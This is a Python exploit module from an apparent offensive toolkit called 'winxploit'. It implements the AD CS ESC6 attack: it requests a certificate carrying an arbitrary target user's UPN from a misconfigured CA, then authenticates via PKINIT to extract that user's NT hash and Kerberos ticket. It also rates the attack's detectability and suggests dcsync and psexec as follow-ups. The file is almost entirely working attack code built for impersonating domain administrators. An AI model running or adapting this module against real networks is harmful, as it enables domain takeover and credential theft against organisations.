"""
winxploit.modules.ad.adcs.esc6 - ESC6: EDITF_ATTRIBUTESUBJECTALTNAME2
=======================================================================

Exploits **ESC6** -- a CA-level misconfiguration where the
``EDITF_ATTRIBUTESUBJECTALTNAME2`` flag is enabled on the Certificate
Authority.  This flag allows any certificate requester to specify a
Subject Alternative Name (SAN) in any certificate request, regardless
of the template configuration.

**Vulnerability conditions**:

1. The CA has the ``EDITF_ATTRIBUTESUBJECTALTNAME2`` flag set in its
   policy module configuration (``ICertPolicy::EditFlags``).
2. The attacker can enroll in any template with client authentication EKU.

This flag effectively turns *every* template into an ESC1-vulnerable
template because the requester can always append a SAN.

**Attack flow**:

1. Verify the flag is enabled on the CA.
2. Request a certificate from any template with client auth EKU, adding
   the target user's UPN in the SAN via the request attributes.
3. Authenticate with the certificate to obtain TGT/NT hash.

**OPSEC Considerations**:

- Standard certificate enrollment event.
- The SAN in the certificate differs from the enrolling identity, which
  may trigger monitoring in mature environments.
- OPSEC rating: MEDIUM.

**Note**: Microsoft patched this in May 2022 (KB5014754).  Post-patch,
the CA ignores the SAN attribute unless the template explicitly allows
it.  This module is effective against unpatched CAs.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg


class ESC6Module(BaseModule):
    """Exploit ESC6: abuse EDITF_ATTRIBUTESUBJECTALTNAME2 flag to request
    certificates with arbitrary SANs from any template.

    Typical usage::

        use ad/adcs/esc6
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TEMPLATE_NAME User
        set TARGET_USER administrator@corp.local
        run
    """

    name = "ad/adcs/esc6"
    description = (
        "ESC6 -- abuse EDITF_ATTRIBUTESUBJECTALTNAME2 CA flag to specify "
        "arbitrary SANs in any certificate request"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://support.microsoft.com/en-us/topic/kb5014754",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Certificate enrollment event (Event ID 4887) with attacker-specified SAN",
        "PKINIT Kerberos authentication events",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Certificate template with client auth EKU",
            option_type=OptionType.STRING,
            required=True,
            default="User",
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user UPN to impersonate",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme for Certipy",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    async def check(self, session: Any) -> CheckResult:
        """Check if the CA has EDITF_ATTRIBUTESUBJECTALTNAME2 enabled."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            ca_name = self.get_option("CA_NAME")
            for ca in find_result.cas:
                if ca.ca_name.lower() == ca_name.lower():
                    if any("ESC6" in v.upper() for v in ca.vulnerabilities):
                        return CheckResult.likely_vulnerable(
                            confidence=0.95,
                            details=(
                                f"CA '{ca_name}' has EDITF_ATTRIBUTESUBJECTALTNAME2 "
                                f"flag enabled (ESC6)"
                            ),
                        )
                    if ca.user_specified_san and ca.user_specified_san.lower() in (
                        "enabled", "true", "yes",
                    ):
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"CA '{ca_name}' has User Specified SAN: "
                                f"{ca.user_specified_san}"
                            ),
                        )

            return CheckResult.not_vulnerable(
                details=(
                    f"CA '{ca_name}' does not appear to have "
                    f"EDITF_ATTRIBUTESUBJECTALTNAME2 enabled"
                ),
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Exploit ESC6: request a certificate with a SAN using the CA flag."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        template_name = self.get_option("TEMPLATE_NAME")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append("  ESC6 -- EDITF_ATTRIBUTESUBJECTALTNAME2 Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  CA:            {ca_name}")
        output_lines.append(f"  Template:      {template_name}")
        output_lines.append(f"  Target user:   {target_user}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # Step 1: Request certificate with SAN via EDITF flag
            output_lines.append(
                "[*] Step 1: Requesting certificate with SAN (via EDITF flag) ..."
            )
            output_lines.append(
                "[*]   The CA flag allows SAN specification regardless of template"
            )

            req_result = await wrapper.req(
                session,
                ca=ca_name,
                template=template_name,
                upn=target_user,
                scheme=scheme,
            )

            if not req_result.success or not req_result.pfx_path:
                return ModuleResult.failure(
                    error=(
                        f"Certificate request failed. This may indicate the CA "
                        f"has been patched (KB5014754). "
                        f"Errors: {'; '.join(req_result.errors) or 'Unknown'}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Certificate obtained!")
            output_lines.append(f"[+]   PFX: {req_result.pfx_path}")
            artifacts.append(Artifact(
                artifact_type=ArtifactType.FILE,
                path=req_result.pfx_path,
                action=ArtifactAction.CREATED,
                description=f"ESC6 certificate for {target_user}",
            ))
            output_lines.append("")

            # Step 2: PKINIT authentication
            output_lines.append("[*] Step 2: Authenticating via PKINIT ...")
            auth_result = await wrapper.auth(
                session,
                pfx=req_result.pfx_path,
                domain=domain,
                dc_ip=self.get_option("RHOST"),
            )

            if auth_result.success and auth_result.nt_hash:
                output_lines.append("[+] PKINIT authentication successful!")
                output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                credentials.append(CredentialInfo(
                    cred_type="ntlm_hash",
                    domain=domain,
                    username=auth_result.username or target_user,
                    value=auth_result.nt_hash,
                    source=f"ESC6 EDITF flag on CA '{ca_name}'",
                ))
                if auth_result.ccache_path:
                    output_lines.append(f"[+]   ccache: {auth_result.ccache_path}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description=f"TGT for {target_user}",
                    ))
            else:
                output_lines.append("[-] PKINIT authentication failed")

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC6 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append("  Certificate obtained: Yes")
            output_lines.append(
                f"  PKINIT auth:          {'Success' if auth_result.success else 'Failed'}"
            )
            if auth_result.nt_hash:
                output_lines.append(f"  NT hash:              {auth_result.nt_hash}")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC6 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC6",
                "ca_name": ca_name,
                "template_name": template_name,
                "target_user": target_user,
                "certificate_obtained": req_result.success,
                "pkinit_success": auth_result.success,
                "nt_hash": auth_result.nt_hash,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=["credential/kerberos/dcsync", "lateral/psexec"],
            start_time=start_time,
            end_time=end_time,
        )

    def _build_wrapper(self) -> CertipyWrapper:
        """Construct a CertipyWrapper with input validation."""
        target = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        sanitize_command_arg(target)
        sanitize_command_arg(domain)
        sanitize_command_arg(username)
        if password:
            sanitize_command_arg(password)
        if ntlm_hash:
            sanitize_command_arg(ntlm_hash)

        return CertipyWrapper(
            target=target,
            domain=domain,
            username=username,
            password=password,
            ntlm_hash=ntlm_hash,
        )
